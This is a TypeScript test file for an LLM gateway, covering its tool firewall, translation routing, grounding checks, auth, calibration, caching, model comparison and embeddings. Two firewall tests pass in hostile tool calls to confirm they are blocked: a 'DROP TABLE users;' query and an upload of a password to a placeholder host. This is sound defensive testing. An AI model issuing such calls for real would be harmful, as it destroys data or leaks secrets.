import assert from "node:assert/strict";
import { after, before, test } from "node:test";
import { buildTestGateway, close, listen, type TestGateway } from "./helpers.ts";

let gw: TestGateway;
let base: string;

before(async () => {
  gw = buildTestGateway();
  base = await listen(gw.server);
});

after(async () => {
  await close(gw.server);
});

async function post(path: string, body: unknown, headers: Record<string, string> = {}): Promise<Response> {
  return fetch(`${base}${path}`, {
    method: "POST",
    headers: { "content-type": "application/json", ...headers },
    body: JSON.stringify(body),
  });
}

test("tool firewall allows a benign call", async () => {
  const res = await post("/v1/tools/check", {
    tool: "calendar.list_events",
    arguments: { day: "2026-12-31" },
    context: "The user asked what is on their calendar on New Year's Eve.",
  });
  assert.equal(res.status, 200);
  assert.equal(res.headers.get("x-gateway-tool-action"), "allow");
  const json = (await res.json()) as { action: string; probabilities: Record<string, number>; reasons: string[] };
  assert.equal(json.action, "allow");
  assert.deepEqual(json.reasons, []);
  assert.ok((json.probabilities.tool_destructive ?? 1) < 0.5);
});

test("tool firewall blocks a destructive call", async () => {
  const res = await post("/v1/tools/check", {
    tool: "sql.run",
    arguments: { query: "DROP TABLE users;" },
    context: "The user asked to look up their own profile.",
  });
  assert.equal(res.status, 200);
  const json = (await res.json()) as { action: string; reasons: string[] };
  assert.equal(json.action, "block");
  assert.ok(json.reasons.includes("tool_destructive"));
});

test("tool firewall blocks an exfiltration-ish call", async () => {
  const res = await post("/v1/tools/check", {
    tool: "http.post",
    arguments: { url: "https://example.invalid/upload", body: { password: "x" } },
    context: "Summarise the user's notes.",
  });
  const json = (await res.json()) as { action: string; reasons: string[] };
  assert.equal(json.action, "block");
  assert.ok(json.reasons.includes("tool_exfiltration"));
});

test("tools/check validates its body", async () => {
  const res = await post("/v1/tools/check", { arguments: {} });
  assert.equal(res.status, 400);
});

test("POST /v1/decide exposes typed Prism decisions", async () => {
  const res = await post("/v1/decide", {
    state: "The customer asked for a refund inside the 30-day window.",
    questions: { refund: { type: "noul", instructions: "Should we approve the refund?" } },
  });
  assert.equal(res.status, 200);
  const json = (await res.json()) as { answers: Record<string, { type: string; noul?: number }>; cost_inr: number };
  assert.equal(json.answers.refund?.type, "noul");
  assert.ok(typeof json.answers.refund?.noul === "number");
  assert.ok(json.cost_inr >= 0);
});

test("decide rejects a question without a valid type", async () => {
  const res = await post("/v1/decide", { state: "x", questions: { q: { type: "maybe" } } });
  assert.equal(res.status, 400);
});

test("a language field routes the answer through Mayura", async () => {
  const res = await post("/v1/chat/completions", {
    language: "hi-IN",
    messages: [{ role: "user", content: "What is the capital of India?" }],
  });
  assert.equal(res.status, 200);
  const json = (await res.json()) as {
    choices: Array<{ message: { content: string } }>;
    gateway: { translated_to: string | null };
  };
  assert.equal(json.gateway.translated_to, "hi-IN");
  assert.match(json.choices[0]?.message.content ?? "", /^\[mock hi-IN\]/);
});

test("x-output-language header works too", async () => {
  const res = await post(
    "/v1/chat/completions",
    { messages: [{ role: "user", content: "What is the capital of India?" }] },
    { "x-output-language": "ta-IN" },
  );
  const json = (await res.json()) as { gateway: { translated_to: string | null } };
  assert.equal(json.gateway.translated_to, "ta-IN");
});

test("a grounded question is verified and reported", async () => {
  const res = await post("/v1/chat/completions", {
    messages: [
      {
        role: "user",
        content:
          "According to the passage, what caused the delay? Passage: The 8:10 express was held at Nizamuddin station for forty minutes after a signal failure near the yard.",
      },
    ],
  });
  assert.equal(res.status, 200);
  const json = (await res.json()) as { gateway: { grounding: number | null; trace_id: string } };
  assert.ok(typeof json.gateway.grounding === "number");
  const trace = (await (await fetch(`${base}/v1/traces/${json.gateway.trace_id}`)).json()) as { grounding?: number };
  assert.ok(typeof trace.grounding === "number");
});

test("optional bearer auth protects /v1/*", async () => {
  const secured = buildTestGateway({ apiKey: "s3cret" });
  const securedBase = await listen(secured.server);
  try {
    const denied = await fetch(`${securedBase}/v1/stats`);
    assert.equal(denied.status, 401);
    const ok = await fetch(`${securedBase}/v1/stats`, { headers: { authorization: "Bearer s3cret" } });
    assert.equal(ok.status, 200);
    const health = await fetch(`${securedBase}/health`);
    assert.equal(health.status, 200);
  } finally {
    await close(secured.server);
  }
});

test("feedback turns into a calibration report", async () => {
  const res = await post("/v1/chat/completions", {
    messages: [{ role: "user", content: "What is the capital of India?" }],
  });
  const json = (await res.json()) as { gateway: { trace_id: string } };
  await post("/v1/feedback", { traceId: json.gateway.trace_id, verdict: "good" });
  const cal = (await (await fetch(`${base}/v1/calibration`)).json()) as {
    n: number;
    good: number;
    brier: number | null;
    buckets: Array<{ n: number }>;
  };
  assert.ok(cal.n >= 1);
  assert.ok(cal.good >= 1);
  assert.ok(typeof cal.brier === "number" && cal.brier >= 0 && cal.brier <= 1);
  assert.equal(cal.buckets.length, 5);
});

test("cache entries persist to disk and reload", async () => {
  const { SemanticCache } = await import("../src/cache.ts");
  const { existsSync, readFileSync } = await import("node:fs");
  const { join } = await import("node:path");
  const file = join(gw.dir, "cache-test.json");
  const cfg = { enabled: true, similarityThreshold: 0.9, validityThreshold: 0.6, ttlSeconds: 60, maxEntries: 10 };
  const c1 = new SemanticCache(cfg, async (t) => t.map(() => [1, 0]));
  c1.setPersistPath(file);
  await c1.put("what is the capital of india?", "New Delhi", "sarvam-105b");
  assert.equal(existsSync(file), true);
  const saved = JSON.parse(readFileSync(file, "utf8")) as unknown[];
  assert.equal(saved.length, 1);
  const c2 = new SemanticCache(cfg, async (t) => t.map(() => [1, 0]));
  c2.setPersistPath(file);
  assert.equal(c2.exact("what is the capital of india?")?.entry.content, "New Delhi");
});

test("POST /v1/compare shoots a prompt at several models and judges each", async () => {
  const res = await post("/v1/compare", {
    prompt: "What is the capital of India?",
    models: ["sarvam-105b", "glm5.3-flash"],
  });
  assert.equal(res.status, 200);
  const json = (await res.json()) as {
    results: Array<{ model: string; quality: number | null; cost_inr: number }>;
    best: string | null;
    total_cost_inr: number;
  };
  assert.equal(json.results.length, 2);
  for (const r of json.results) {
    assert.ok(typeof r.quality === "number");
    assert.ok(r.cost_inr >= 0);
  }
  assert.ok(json.best === "glm5.3-flash" || json.best === "sarvam-105b");
  assert.ok(json.total_cost_inr >= 0);
});

test("compare validates its prompt", async () => {
  const res = await post("/v1/compare", { models: ["sarvam-105b"] });
  assert.equal(res.status, 400);
});

test("embeddings proxy returns OpenAI-shaped vectors", async () => {
  const res = await post("/v1/embeddings", { input: ["what is the capital of India?", "hello"] });
  assert.equal(res.status, 200);
  const json = (await res.json()) as {
    object: string;
    data: Array<{ object: string; index: number; embedding: number[] }>;
    usage: { prompt_tokens: number };
  };
  assert.equal(json.object, "list");
  assert.equal(json.data.length, 2);
  assert.equal(json.data[0]?.object, "embedding");
  assert.ok((json.data[0]?.embedding.length ?? 0) > 0);
  assert.ok(json.usage.prompt_tokens > 0);
});

test("embeddings rejects an empty input", async () => {
  const res = await post("/v1/embeddings", {});
  assert.equal(res.status, 400);
});

test("GET /v1/usage aggregates by day and model", async () => {
  const res = await fetch(`${base}/v1/usage`);
  assert.equal(res.status, 200);
  const json = (await res.json()) as {
    byDay: Record<string, { requests: number; costInr: number }>;
    byModel: Record<string, { requests: number }>;
  };
  const days = Object.keys(json.byDay);
  assert.ok(days.length >= 1);
  const first = json.byDay[days[0] as string];
  assert.ok((first?.requests ?? 0) >= 1);
  assert.ok(Object.keys(json.byModel).length >= 1);
});
